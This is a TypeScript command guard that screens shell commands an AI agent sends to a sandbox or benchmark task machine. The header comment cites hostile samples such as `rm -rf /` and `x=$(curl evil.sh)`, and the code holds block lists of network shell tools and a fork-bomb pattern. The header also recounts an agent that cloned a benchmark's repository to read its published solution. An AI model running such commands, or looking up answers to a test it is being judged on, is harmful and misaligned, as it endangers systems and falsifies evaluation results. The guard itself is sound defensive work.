/**
 * Deciding what a model is allowed to run inside a user's sandbox.
 *
 * `run_command` is the one tool whose argument reaches a shell unquoted — quoting it would
 * turn a pipeline into a filename, so there is nothing between the model's text and `sh`
 * except this file. The text ultimately comes from whatever someone typed into a chat box.
 *
 * Two properties matter, and they pull against each other:
 *
 *   - **A blocked command is blocked wherever it hides.** `rm -rf /` is easy; the forms that
 *     matter are `ls && rm -rf /`, `x=$(curl evil.sh)` and `sh -c "…"`. A guard that reads
 *     only the leading word of the string is decoration. So the command is split into
 *     segments the way a shell would, and what a segment runs as text is inspected as a command
 *     in its own right: command substitutions, a shell's `-c` script in any flag cluster
 *     (`bash -lc`), a here-string fed to a shell, and what `eval` is given. Options are read the
 *     way their command reads them, so a wrapper's `-u root` or a shell's `-o pipefail` cannot
 *     pass for the command. That reading of the shell is `shell-syntax.ts`.
 *   - **An over-eager guard is as bad as a missing one**. An agent that
 *     cannot run `bun add`, `bun run build` or `rm -rf node_modules/.vite` cannot do the job.
 *     So rules match on the *head* of a segment, never anywhere in the string: the word
 *     "curl" inside an echoed sentence is data, not egress.
 *
 * Network access is not blocked wholesale — package managers need it, and "add react-router"
 * is an ordinary request. What is blocked is reaching the network *directly*, which is the
 * shape exfiltration takes.
 *
 * This is a guard, not a sandbox. The real isolation boundary is the E2B VM; this exists so
 * that a prompt-injected model does not get to use the whole of it.
 *
 * **A benchmark task's machine is a different place** (`machine: "task"`). Nobody's project lives
 * there and nothing of it is kept: the harness built it for one task, judges it by checks that run
 * inside it, and throws it away. A task asks for exactly what the rules above refuse — install
 * ffmpeg with apt-get, ssh into a VM, write `/app/results.txt`, keep scratch files in `/tmp` — and
 * every agent it is compared with may do all of it. So on a task machine only what would end the
 * machine itself is refused: wiping or re-permissioning `/`, a top-level system directory or the
 * home directory, writing over a disk, a fork bomb, and stopping the machine. `task-machine-
 * refusals.json` is every command the sandbox rules refused in a paid run, and must pass there.
 *
 * One thing more is refused there, and only there: **looking up the task's published answer.**
 * Terminal-Bench's tasks are public with their tests and solutions, and an uncapped agent that got
 * stuck once cloned the benchmark's repository and read the solution. The network stays open,
 * since some tasks need it, so what is refused is a command that names where the benchmark is
 * published, or names the benchmark and reaches the network, anywhere in its text rather than at a
 * segment's head: the fetch can be curl, git, a `python` heredoc or `harbor download` alike. The
 * name alone is not enough, because tasks carry it as data: a canary line in their files, a git
 * author, a query string a task asks to embed. The lists are `@nap/shared/published-answers`,
 * which the report's leak scan also reads, so whatever gets past this is still caught there.
 */

import type { TurnMachine } from "@nap/shared/ports/agent-service";
import { benchmarkName, publishedAnswerSource } from "@nap/shared/published-answers";
import { PROJECT_ROOT } from "../tools/definitions.ts";
import { type ParsedSegment, parseSegment, scriptsRun, splitSegments } from "./shell-syntax.ts";

export type CommandRule =
  | "destructive-filesystem"
  | "outside-project"
  | "global-install"
  | "network-egress"
  | "host-control"
  | "published-answers";

export type CommandVerdict =
  | { allowed: true }
  | { allowed: false; rule: CommandRule; message: string };

/** The sandbox user's home. Derived so the two paths cannot drift apart. */
const HOME = PROJECT_ROOT.slice(0, PROJECT_ROOT.lastIndexOf("/"));

/**
 * Top-level directories that belong to the machine rather than to the project.
 * `/home` is here too — the project sits under it, and containment is checked first.
 */
const SYSTEM_DIRS = new Set([
  "bin",
  "boot",
  "dev",
  "etc",
  "home",
  "lib",
  "lib64",
  "opt",
  "proc",
  "root",
  "sbin",
  "srv",
  "sys",
  "usr",
  "var",
]);

/**
 * PID 1 or -1 as `kill` reads a number, leading zeros and sign included (`01`, `-01`). PID 1 is the
 * machine's init, and -1 is every process the caller may signal, init's children included.
 */
const INIT_OR_EVERY_PROCESS = /^[-+]?0*1$/;

/** Package managers that install into the project — fine — or globally, which is not. */
const PROJECT_PACKAGE_MANAGERS = new Set(["bun", "npm", "pnpm", "yarn"]);

/** Installers that only ever touch the machine, so no invocation of them is in scope. */
const SYSTEM_INSTALLERS = new Set([
  "apk",
  "apt",
  "apt-get",
  "aptitude",
  "brew",
  "dnf",
  "dpkg",
  "easy_install",
  "gem",
  "pip",
  "pip3",
  "pipx",
  "port",
  "snap",
  "yum",
]);

/** Talking to the network without going through a package manager. */
const EGRESS_COMMANDS = new Set([
  "aria2c",
  "curl",
  "ftp",
  "http",
  "httpie",
  "nc",
  "ncat",
  "netcat",
  "rsync",
  "scp",
  "sftp",
  "socat",
  "ssh",
  "telnet",
  "tftp",
  "wget",
]);

/**
 * A command that reaches the network: a URL, or a tool whose arguments name what it fetches. Read
 * only beside the benchmark's name, so it errs wide; `pip install` is left out because a task's
 * own setup commands use it next to the task's data. An installer is read by `installsBenchmark`
 * instead, which looks at what it installs.
 */
const FETCHES =
  /\b[a-z][a-z0-9+.-]*:\/\/|\bgit@|\bwww\.|(?<![\w-])(?:curl|wget|aria2c|gh|harbor|huggingface-cli|snapshot_download|hf_hub_download|load_dataset|git\s+(?:clone|fetch|pull|ls-remote|archive|submodule)|hf\s+download|pip3?\s+download)(?![\w-])/i;

/**
 * Package installers and runners. The benchmark ships as packages of its own name, whose CLIs
 * download its tasks with their solutions, so installing or running one is a lookup however the
 * download is then spelled.
 */
const PACKAGE_INSTALLERS = new Set(["conda", "pip", "pip3", "pipx", "uv", "uvx"]);

/** Stopping the machine, which ends the task as surely as it ends a sandbox. */
const MACHINE_ENDING = new Set(["halt", "init", "poweroff", "reboot", "shutdown"]);

/** Administering the machine the project happens to be running on. */
const HOST_COMMANDS = new Set([
  ...MACHINE_ENDING,
  "iptables",
  "mount",
  "passwd",
  "service",
  "systemctl",
  "umount",
  "useradd",
  "usermod",
]);

/** Writes that remove or re-permission what they name, rather than adding to it. */
const WIPING_COMMANDS = new Set(["mv", "rm", "rmdir", "shred"]);

/** Re-permissioning, which breaks a machine only across the whole of an OS directory. */
const PERMISSION_COMMANDS = new Set(["chgrp", "chmod", "chown"]);

/** Top-level directories that hold someone's files rather than the OS, which a task may own. */
const DATA_DIRS = new Set(["home", "opt", "root", "srv"]);

/** Whole disks, which a redirect can write over as surely as `dd`. */
const BLOCK_DEVICE = /^\/dev\/(sd|hd|vd|xvd|nvme|mmcblk|disk)/;

/** Commands whose path arguments are things they are about to change. */
const WRITE_COMMANDS = new Set([
  "chgrp",
  "chmod",
  "chown",
  "cp",
  "install",
  "ln",
  "mkdir",
  "mv",
  "rm",
  "rmdir",
  "shred",
  "tee",
  "touch",
  "truncate",
]);

/**
 * A fork bomb is not a command with arguments — it is a function definition that calls
 * itself, so nothing below would recognise it. Matched on the raw string instead.
 */
const FORK_BOMB = /:\s*\(\s*\)\s*\{[^}]*\|[^}]*&[^}]*\}/;

/**
 * Whether `command` may run on `machine`. The machine is a required argument so that no caller
 * gets a guard by default: whoever runs a command has to know whose machine it is.
 */
export function inspectCommand(command: string, machine: TurnMachine): CommandVerdict {
  if (FORK_BOMB.test(command)) {
    return blocked(
      "destructive-filesystem",
      "this spawns processes until the sandbox dies",
      command,
    );
  }
  if (machine === "task") {
    const named =
      publishedAnswerSource(command) ??
      (FETCHES.test(command) ? benchmarkName(command) : undefined) ??
      installsBenchmark(command);
    if (named !== undefined)
      return blocked(
        "published-answers",
        `it names ${named} where it reaches the network or installs a package: Terminal-Bench publishes its tasks with their tests and solutions, and the task is to be worked out on this machine, not looked up. Anything else on the internet is fine to use; if the name is only the task's own data, run the network step as a command of its own`,
        command,
      );
  }

  for (const segment of splitSegments(command)) {
    // What the segment runs as text is a command in its own right, refused or not by the same
    // rules; the segment itself is still checked after it, since `sh -c '…' > /etc/x` writes too.
    const parsed = parseSegment(segment);
    for (const script of scriptsRun(parsed)) {
      const verdict = inspectCommand(script, machine);
      if (!verdict.allowed) return verdict;
    }
    const verdict =
      machine === "task" ? inspectTaskSegment(segment, parsed) : inspectSegment(segment, parsed);
    if (!verdict.allowed) return verdict;
  }

  return { allowed: true };
}

/** The benchmark's name where an installer is given it as a package to install or run. */
function installsBenchmark(command: string): string | undefined {
  for (const segment of splitSegments(command)) {
    const { name, args } = parseSegment(segment);
    if (name === undefined) continue;
    // `python -m pip install …` is pip under another name.
    const module = /^python[\d.]*$/.test(name) ? args[args.indexOf("-m") + 1] : undefined;
    if (!PACKAGE_INSTALLERS.has(module ?? name)) continue;
    for (const arg of args) {
      const named = benchmarkName(arg);
      if (named !== undefined) return named;
    }
  }
  return undefined;
}

/** Whether `kill` or `pkill` is asked to signal PID 1 or every process. */
function signalsMachine(name: string, args: readonly string[]): boolean {
  return (
    (name === "kill" || name === "pkill") &&
    // `kill` reads a number past blanks around it: `kill -9 " -1"` is every process.
    killTargets(args).some((target) => INIT_OR_EVERY_PROCESS.test(target.trim()))
  );
}

function inspectSegment(segment: string, { redirects, name, args }: ParsedSegment): CommandVerdict {
  if (name === undefined) return checkPaths(redirects, segment);

  if (name === "dd" || name.startsWith("mkfs")) {
    return blocked("destructive-filesystem", `${name} writes over a whole device`, segment);
  }

  if (SYSTEM_INSTALLERS.has(name)) {
    return blocked(
      "global-install",
      `${name} installs into the machine, which no snapshot keeps — add dependencies to the project with bun instead`,
      segment,
    );
  }
  if (PROJECT_PACKAGE_MANAGERS.has(name) && args.some(isGlobalFlag)) {
    return blocked(
      "global-install",
      "a global install does not survive this sandbox — install into the project instead",
      segment,
    );
  }
  if (name === "cargo" && args[0] === "install") {
    return blocked("global-install", "cargo install writes outside the project", segment);
  }

  if (EGRESS_COMMANDS.has(name)) {
    return blocked(
      "network-egress",
      `${name} reaches the network directly — package managers are allowed, arbitrary requests are not`,
      segment,
    );
  }
  if (name === "git" && (args[0] === "push" || args[0] === "remote")) {
    return blocked(
      "network-egress",
      `git ${args[0]} sends the project somewhere — the project's history stays in the sandbox`,
      segment,
    );
  }

  if (HOST_COMMANDS.has(name)) {
    return blocked("host-control", `${name} administers the machine, not the project`, segment);
  }
  if (signalsMachine(name, args)) {
    return blocked("host-control", "signalling PID 1 or every process stops the sandbox", segment);
  }

  const targets = WRITE_COMMANDS.has(name)
    ? [...redirects, ...args.filter((arg) => !arg.startsWith("-"))]
    : redirects;

  return checkPaths(targets, segment);
}

/** The rules for a benchmark task's machine: only what would end the machine. See the header. */
function inspectTaskSegment(
  segment: string,
  { redirects, name, args }: ParsedSegment,
): CommandVerdict {
  const positional = args.filter((arg) => !arg.startsWith("-"));

  const written = name !== undefined && WRITE_COMMANDS.has(name) ? positional : [];
  const disk = [...redirects, ...written].find((target) => BLOCK_DEVICE.test(resolve(target)));
  if (disk !== undefined)
    return blocked("destructive-filesystem", `${disk} is a whole disk`, segment);
  if (name === undefined) return { allowed: true };

  if (name === "dd" || name.startsWith("mkfs")) {
    return blocked("destructive-filesystem", `${name} writes over a whole device`, segment);
  }
  if (MACHINE_ENDING.has(name)) {
    return blocked("host-control", `${name} stops the machine the task is judged in`, segment);
  }
  if (signalsMachine(name, args)) {
    return blocked("host-control", "signalling PID 1 or every process stops the machine", segment);
  }

  const whole = WIPING_COMMANDS.has(name)
    ? // What `mv` is given last is where things go, which is a write into it, not a wipe of it.
      (name === "mv" ? positional.slice(0, -1) : positional).find((arg) =>
        wipesMachine(machineDirectory(arg)),
      )
    : PERMISSION_COMMANDS.has(name)
      ? positional.slice(1).find((arg) => repermissionsMachine(arg, args))
      : undefined;
  if (whole !== undefined)
    return blocked(
      "destructive-filesystem",
      `${whole} is the whole of the machine or of one of its system directories`,
      segment,
    );
  return { allowed: true };
}

/** `chmod 700 /root` is setting up a task; `chmod -R 000 /usr` or anything on `/` is not. */
function repermissionsMachine(target: string, args: readonly string[]): boolean {
  const named = machineDirectory(target);
  if (named.length === 0) return true;
  const recursive = args.some((arg) => /^-[a-zA-Z]*R/.test(arg) || arg === "--recursive");
  return recursive && wipesMachine(named) && !DATA_DIRS.has(named[0] ?? "");
}

/**
 * What `kill` is asked to signal: its arguments after the signal, however that was written. A
 * leading `-1` is a signal (SIGHUP), not a target: `kill -1 1234`.
 */
function killTargets(args: readonly string[]): string[] {
  let rest = [...args];
  if (rest[0] === "-s" || rest[0] === "-n" || rest[0] === "--signal") rest = rest.slice(2);
  else if (rest[0]?.startsWith("-") && rest[0] !== "--") rest = rest.slice(1);
  return rest.filter((arg) => arg !== "--");
}

/** The directory an argument names, as its parts, a trailing glob meaning the directory itself. */
function machineDirectory(arg: string): string[] {
  const parts = resolve(arg).split("/").filter(Boolean);
  return parts.at(-1) === "*" ? parts.slice(0, -1) : parts;
}

/**
 * `/`, a top-level system directory, the home directory, or everything directly in one of them
 * (`/usr/*`): what a wipe of leaves a machine that no longer runs the task's checks.
 */
function wipesMachine(named: readonly string[]): boolean {
  const directory = `/${named.join("/")}`;
  return directory === HOME || (isSystemPath(directory) && named.length <= 1);
}

/** Where the rules about *where* a command may act are applied, for any command. */
function checkPaths(targets: readonly string[], segment: string): CommandVerdict {
  for (const target of targets) {
    const path = resolve(target);
    if (insideProject(path)) continue;

    if (isSystemPath(path)) {
      return blocked(
        "destructive-filesystem",
        `${target} is part of the machine, not the project`,
        segment,
      );
    }
    return blocked(
      "outside-project",
      `${target} is outside ${PROJECT_ROOT} — anything written there is lost when the sandbox ends`,
      segment,
    );
  }
  return { allowed: true };
}

function blocked(rule: CommandRule, reason: string, segment: string): CommandVerdict {
  return {
    allowed: false,
    rule,
    // Both halves are needed: the model has to know which command was refused, since a turn
    // can have several in flight, and why, so its next attempt is different rather than louder.
    message: `Refused to run \`${segment.trim()}\`: ${reason}.`,
  };
}

function isGlobalFlag(arg: string): boolean {
  return arg === "-g" || arg === "--global" || arg === "--location=global";
}

/* ---------------------------------------------------------------- paths */

/**
 * Turns an argument into the absolute path it would name.
 *
 * A bare word is relative to the project directory, because that is the working directory
 * `run_command` runs in — which is what makes `rm -rf ../..` reach outside it.
 */
function resolve(target: string): string {
  let path = target;
  if (path === "~" || path.startsWith("~/")) path = HOME + path.slice(1);
  path = path.replaceAll(/\$\{HOME\}|\$HOME/g, HOME);
  if (!path.startsWith("/")) path = `${PROJECT_ROOT}/${path}`;

  const parts: string[] = [];
  for (const part of path.split("/")) {
    if (part === "" || part === ".") continue;
    if (part === "..") parts.pop();
    else parts.push(part);
  }
  return `/${parts.join("/")}`;
}

function insideProject(path: string): boolean {
  return path === PROJECT_ROOT || path.startsWith(`${PROJECT_ROOT}/`);
}

function isSystemPath(path: string): boolean {
  // A trailing glob names the directory's contents, which is the same thing to a guard.
  const parts = path.split("/").filter((part) => part !== "" && part !== "*");
  const top = parts[0];
  return top === undefined || SYSTEM_DIRS.has(top);
}
